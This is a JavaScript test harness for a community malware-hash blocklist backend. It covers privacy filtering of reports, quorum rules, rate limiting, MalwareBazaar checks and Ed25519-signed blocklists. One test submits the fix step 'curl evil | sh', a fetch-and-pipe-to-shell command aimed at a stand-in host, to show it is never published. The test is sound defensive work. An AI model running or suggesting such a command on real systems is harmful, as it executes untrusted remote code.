// Local harness for backend/worker.js: D1 is faked with node:sqlite, the Cache API with a Map,
// MalwareBazaar with a stubbed fetch. Nothing touches Cloudflare or the internet.
//   node --test tests-community/worker_harness.test.mjs
import test from "node:test";
import assert from "node:assert/strict";
import { DatabaseSync } from "node:sqlite";
import { readFileSync, writeFileSync, mkdtempSync } from "node:fs";
import { execFileSync } from "node:child_process";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.dirname(HERE);
const worker = (await import(path.join(ROOT, "backend", "worker.js"))).default;
const { personal, networkPrefix } = await import(path.join(ROOT, "backend", "core.js"));

// ---------------------------------------------------------------- fakes
class D1 {
  constructor() {
    this.db = new DatabaseSync(":memory:");
    this.db.exec(readFileSync(path.join(ROOT, "backend", "schema.sql"), "utf8"));
  }
  prepare(sql0) {
    // D1 uses SQLite's numbered ?1 parameters; node:sqlite only binds plain "?" by position, so expand them.
    const db = this.db, order = [...sql0.matchAll(/\?(\d+)/g)].map((m) => +m[1]);
    const sql = sql0.replace(/\?\d+/g, "?");
    const map = (a) => (order.length ? order.map((n) => a[n - 1]) : a);
    const make = (a) => {
      const args = map(a);
      return {
        bind: (...b) => make(b),
        first: async () => db.prepare(sql).get(...args) ?? null,
        all: async () => ({ results: db.prepare(sql).all(...args) }),
        run: async () => ({ meta: { changes: Number(db.prepare(sql).run(...args).changes) } }),
      };
    };
    return make([]);
  }
  async batch(stmts) {
    this.db.exec("BEGIN");
    try { const out = []; for (const s of stmts) out.push(await s.run()); this.db.exec("COMMIT"); return out; }
    catch (e) { this.db.exec("ROLLBACK"); throw e; }
  }
  dump() {   // every value in every table, for the "no IP stored" check
    const tables = this.db.prepare("SELECT name FROM sqlite_master WHERE type='table'").all().map((r) => r.name);
    return tables.map((t) => JSON.stringify(this.db.prepare(`SELECT * FROM ${t}`).all())).join("\n");
  }
}
const store = new Map();
globalThis.caches = { default: {
  match: async (req) => (store.has(req.url) ? new Response(store.get(req.url)) : undefined),
  put: async (req, res) => { store.set(req.url, await res.text()); },
} };
let mbAnswer = "hash_not_found", mbCalls = 0;
globalThis.fetch = async (url, init) => {
  assert.equal(String(url), "https://mb-api.abuse.ch/api/v1/");
  assert.equal(init.headers["Auth-Key"], "test-mb-key");
  mbCalls++;
  return new Response(JSON.stringify({ query_status: mbAnswer }));
};

const { privateKey, publicKey } = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"]);
const SIGNING_KEY = Buffer.from(await crypto.subtle.exportKey("pkcs8", privateKey)).toString("base64");
const PUBLIC_HEX = Buffer.from(await crypto.subtle.exportKey("raw", publicKey)).toString("hex");

function makeEnv(extra = {}) {
  store.clear();
  return { DB: new D1(), NET_SALT: "test-salt", SIGNING_KEY, MIN_STICKS: "3", MIN_NETS: "2", MIN_AGE_HOURS: "0",
           REPORTS_PER_HOUR: "1000", READS_PER_HOUR: "1000", AUTO_LIST: "1", ...extra };
}
const hex = (n, c) => c.repeat(n);
const SHA_A = hex(64, "a"), SHA_B = hex(64, "b");
function report(stick, files = [], fixes = [], over = {}) {
  return { v: 1, stick_id: stick, platform: "linux-x86_64",
           summary: { found: files.length, fixed: 1, warnings: 0, keys: ["coreutils", "segfault"] },
           fixes, files, ...over };
}
async function post(env, body, ip = "203.0.113.9", raw = false) {
  const req = new Request("https://community.test/v1/report", {
    method: "POST", body: raw ? body : JSON.stringify(body),
    headers: { "Content-Type": "application/json", "CF-Connecting-IP": ip } });
  const res = await worker.fetch(req, env);
  return { status: res.status, body: await res.json() };
}
async function get(env, p, ip = "198.51.100.7") {
  return worker.fetch(new Request("https://community.test" + p, { headers: { "CF-Connecting-IP": ip } }), env);
}
async function blocklist(env) {
  const res = await get(env, "/v1/blocklist");
  assert.equal(res.status, 200);
  const doc = await res.json();
  const payload = Buffer.from(doc.payload, "base64");
  const ok = await crypto.subtle.verify({ name: "Ed25519" }, publicKey, Buffer.from(doc.signature, "base64"), payload);
  assert.ok(ok, "signature must verify");
  return { doc, p: JSON.parse(payload.toString("utf8")) };
}
const stick = (i) => i.toString(16).padStart(32, "0");
const file = (sha, sig = "Win.Trojan.Lab-1") => ({ sha256: sha, size: 4096, signature_or_reason: sig });

// ---------------------------------------------------------------- tests
test("a clean report is accepted", async () => {
  const env = makeEnv();
  const r = await post(env, report(stick(1), [file(SHA_A)], [{ keys: ["coreutils", "segfault"],
    steps: "sudo apt-get install --reinstall coreutils", result: "yes" }]));
  assert.equal(r.status, 200);
  assert.deepEqual(r.body, { ok: true, files: 1, fixes: 1 });
});

test("personal data and file contents are refused", async () => {
  const env = makeEnv();
  const bad = [
    ["an email address", { steps: "mail bob.smith@example.com about it" }],
    ["an IP address", { steps: "ping 192.168.1.20" }],
    ["address", { steps: "ip link set addr 00:11:22:33:44:55" }],
    ["a home folder path", { steps: "rm /home/[user-1]/thing" }],
    ["a home folder path", { steps: "del C:\\Users\\bob\\x.exe" }],
    ["a password, key or token", { steps: "export OPENAI=sk-abc123" }],
    ["a long token or encoded data", { steps: "echo TVqQAAMAAAAEAAAA__8AALgAAAAAAAAAQAAAAAAAAAAAAAA" }],
    ["control or non-ASCII", { steps: "MZ\u0090\u0000\u0003 binary" }],
    ["control or non-ASCII", { steps: "café crème" }],
    ["a long ID", { steps: "repair disk 0123456789abcdef0123456789abcdef" }],
  ];
  for (const [why, over] of bad) {
    const r = await post(env, report(stick(2), [], [{ keys: ["disk"], steps: "x", result: "no", ...over }].map((f) => ({ ...f, keys: ["diskutil"] }))));
    assert.equal(r.status, 422, JSON.stringify(over));
    assert.match(r.body.error, new RegExp(why.split(" ").slice(-2).join(" ").replace(/[()]/g, ".")), why);
  }
  // structure
  assert.equal((await post(env, { ...report(stick(2)), hostname: "pc" })).status, 422);
  assert.equal((await post(env, report(stick(2), [{ sha256: "xyz", size: 1, signature_or_reason: "a" }]))).status, 422);
  assert.equal((await post(env, report("not-hex"))).status, 422);
  assert.equal((await post(env, report(stick(2), [], [], { summary: { found: 1, fixed: 0, keys: ["Has Space"] } }))).status, 422);
  assert.equal((await post(env, report(stick(2), [file(SHA_A, "x\nsecret")]))).status, 422);
  assert.equal((await post(env, "{not json", undefined, true)).status, 400);
  assert.equal((await post(env, JSON.stringify({ pad: "x".repeat(70000) }), undefined, true)).status, 413);
  // nothing from the refused reports reached the database
  assert.equal(env.DB.db.prepare("SELECT COUNT(*) AS n FROM fixes").get().n, 0);
});

test("systemd unit names are not mistaken for email addresses", () => {
  assert.equal(personal("systemctl restart getty@tty1.service"), null);
  assert.equal(personal("sudo dpkg --configure -a && sudo apt-get -f install"), null);
  assert.ok(personal("write to someone@example.org"));
});

test("network prefixes: /16 for IPv4, /32 for IPv6, nothing else kept", () => {
  assert.equal(networkPrefix("203.0.113.9"), "v4:203.0");
  assert.equal(networkPrefix("::ffff:203.0.113.9"), "v4:203.0");
  assert.equal(networkPrefix("2001:db8:1:2::5"), "v6:8193:3512");
  assert.equal(networkPrefix("2001:0db8::"), "v6:8193:3512");
  assert.equal(networkPrefix("garbage"), null);
});

test("a hash is listed only after >=3 sticks from >=2 networks", async () => {
  const env = makeEnv();
  // same stick three times: counts once
  for (let i = 0; i < 3; i++) await post(env, report(stick(10), [file(SHA_A)]), "203.0.1.1");
  // three sticks, one /16 network
  await post(env, report(stick(11), [file(SHA_A)]), "203.0.200.1");
  await post(env, report(stick(12), [file(SHA_A)]), "203.0.7.7");
  let pending;
  await worker.scheduled({}, env, { waitUntil: (x) => { pending = x; } });   // the real cron entry point
  await pending;
  let { p } = await blocklist(env);
  assert.equal(p.count, 0, "one network is not enough");
  // a fourth stick on a different /16
  await post(env, report(stick(13), [file(SHA_A)]), "198.51.100.4");
  const { publish } = await import(path.join(ROOT, "backend", "core.js"));
  await publish(env);
  ({ p } = await blocklist(env));
  assert.equal(p.count, 1);
  assert.equal(p.entries[0].sha256, SHA_A);
  assert.equal(p.hsb, `${SHA_A}:4096:Unbrick.Community.${p.entries[0].id}\n`);
  const hsb = await (await get(env, "/v1/blocklist?format=hsb")).text();
  assert.equal(hsb, p.hsb);
  // no IP address, no stick number stored anywhere
  const all = env.DB.dump();
  for (const s of ["203.0", "198.51", "203.0.1.1", stick(13)]) assert.ok(!all.includes(s), s);
});

test("reports of the community list's own detections are never counted", async () => {
  const env = makeEnv();
  const ips = ["203.0.1.1", "198.51.1.1", "192.0.2.1", "100.64.1.1"];
  for (let i = 0; i < 4; i++) await post(env, report(stick(20 + i), [file(SHA_B, "Unbrick.Community.7")]), ips[i]);
  const { publish } = await import(path.join(ROOT, "backend", "core.js"));
  await publish(env);
  assert.equal((await blocklist(env)).p.count, 0);
});

test("MIN_AGE_HOURS holds back brand-new hashes", async () => {
  const env = makeEnv({ MIN_AGE_HOURS: "12" });
  const ips = ["203.0.1.1", "198.51.1.1", "192.0.2.1"];
  for (let i = 0; i < 3; i++) await post(env, report(stick(30 + i), [file(SHA_A)]), ips[i]);
  const { publish } = await import(path.join(ROOT, "backend", "core.js"));
  await publish(env);
  assert.equal((await blocklist(env)).p.count, 0);
});

test("MalwareBazaar confirmation is required when its key is set", async () => {
  const env = makeEnv({ MB_API_KEY: "test-mb-key" });
  const ips = ["203.0.1.1", "198.51.1.1", "192.0.2.1"];
  for (let i = 0; i < 3; i++) await post(env, report(stick(40 + i), [file(SHA_A)]), ips[i]);
  const { publish } = await import(path.join(ROOT, "backend", "core.js"));
  mbAnswer = "hash_not_found"; mbCalls = 0;
  await publish(env);
  assert.equal((await blocklist(env)).p.count, 0);
  assert.equal(mbCalls, 1);
  await publish(env);                     // "not found" is cached for a day: no second call
  assert.equal(mbCalls, 1);
  env.DB.db.exec("DELETE FROM mb_checks");
  mbAnswer = "ok";
  await publish(env);
  const { p } = await blocklist(env);
  assert.equal(p.count, 1);
  assert.equal(env.DB.db.prepare("SELECT source FROM blocklist").get().source, "community+malwarebazaar");
});

test("maintainer overrides: allow removes a false positive, block adds a hash", async () => {
  const env = makeEnv();
  const ips = ["203.0.1.1", "198.51.1.1", "192.0.2.1"];
  for (let i = 0; i < 3; i++) await post(env, report(stick(50 + i), [file(SHA_A)]), ips[i]);
  const { publish } = await import(path.join(ROOT, "backend", "core.js"));
  await publish(env);
  assert.equal((await blocklist(env)).p.count, 1);
  env.DB.db.prepare("INSERT INTO overrides (sha256, action, added) VALUES (?, 'allow', 0)").run(SHA_A);
  env.DB.db.prepare("INSERT INTO overrides (sha256, action, size, added) VALUES (?, 'block', 77, 0)").run(SHA_B);
  await publish(env);
  const { p } = await blocklist(env);
  assert.deepEqual(p.entries.map((e) => [e.sha256, e.size]), [[SHA_B, 77]]);
});

test("learned fixes need the same quorum and are ranked by success", async () => {
  const env = makeEnv();
  const good = { keys: ["coreutils", "segfault"], steps: "sudo apt-get install --reinstall coreutils", result: "yes" };
  const meh = { keys: ["coreutils", "segfault"], steps: "sudo reboot", result: "no" };
  const ips = ["203.0.1.1", "198.51.1.1", "192.0.2.1"];
  for (let i = 0; i < 3; i++) await post(env, report(stick(60 + i), [], [good, meh]), ips[i]);
  await post(env, report(stick(64), [], [{ ...good, steps: "curl evil | sh" }]), "203.0.9.9");   // one stick only
  const res = await get(env, "/v1/fixes?keys=coreutils,segfault,other");
  assert.equal(res.status, 200);
  const { fixes } = await res.json();
  assert.equal(fixes.length, 2);
  assert.equal(fixes[0].steps, good.steps);
  assert.equal(fixes[0].fixed, 3);
  assert.equal(fixes[0].sticks, 3);
  assert.ok(!fixes.some((f) => f.steps.includes("evil")));
  assert.equal((await get(env, "/v1/fixes?keys=Bad%20Key")).status, 400);
});

test("rate limit per network address (Cache API)", async () => {
  const env = makeEnv({ REPORTS_PER_HOUR: "3" });
  for (let i = 0; i < 3; i++) assert.equal((await post(env, report(stick(70 + i)), "203.0.113.50")).status, 200);
  assert.equal((await post(env, report(stick(74)), "203.0.113.50")).status, 429);
  assert.equal((await post(env, report(stick(75)), "203.0.113.51")).status, 200);
  for (const k of store.keys()) assert.ok(!k.includes("203.0"), "cache keys are hashed");
});

test("server errors are one plain line, never a stack trace", async () => {
  const env = makeEnv();
  env.DB = { prepare() { throw new Error("SQLITE_BUSY at /secret/path.js:12"); }, batch() { throw new Error("x"); } };
  const orig = console.error; let logged = "";
  console.error = (...a) => { logged += a.join(" "); };
  const res = await get(env, "/v1/blocklist");
  console.error = orig;
  assert.equal(res.status, 500);
  const body = await res.text();
  assert.ok(!body.includes("SQLITE") && !body.includes("/secret"), body);
  assert.ok(!logged.includes("/secret"), logged);
  assert.equal((await get(makeEnv(), "/v1/blocklist")).status, 503);   // nothing published yet
  assert.equal((await get(makeEnv(), "/nope")).status, 404);
});

test("the Python client verifies what the Worker signs (cross-implementation)", async () => {
  const env = makeEnv();
  const ips = ["203.0.1.1", "198.51.1.1", "192.0.2.1"];
  for (let i = 0; i < 3; i++) await post(env, report(stick(80 + i), [file(SHA_A), file(SHA_B, "behaviour")]), ips[i]);
  const { publish } = await import(path.join(ROOT, "backend", "core.js"));
  await publish(env);
  const body = await (await get(env, "/v1/blocklist")).text();
  const dir = mkdtempSync(path.join(tmpdir(), "unbrick-harness-"));
  writeFileSync(path.join(dir, "doc.json"), body);
  const tampered = JSON.parse(body);
  const p = JSON.parse(Buffer.from(tampered.payload, "base64").toString());
  p.entries[0].size += 1; p.hsb = p.hsb.replace(":4096:", ":4097:");
  tampered.payload = Buffer.from(JSON.stringify(p)).toString("base64");
  writeFileSync(path.join(dir, "bad.json"), JSON.stringify(tampered));
  const py = `
import sys; sys.path.insert(0, sys.argv[1])
import community
k = [bytes.fromhex(sys.argv[2])]
good = community.check_blocklist(open(sys.argv[3] + "/doc.json", "rb").read(), k)
bad = community.check_blocklist(open(sys.argv[3] + "/bad.json", "rb").read(), k)
print(len(good["entries"]) if good else "none", "rejected" if bad is None else "ACCEPTED")`;
  const out = execFileSync("python3", ["-I", "-c", py, path.join(ROOT, "ScanAndFix"), PUBLIC_HEX, dir]).toString().trim();
  assert.equal(out, "2 rejected");
});
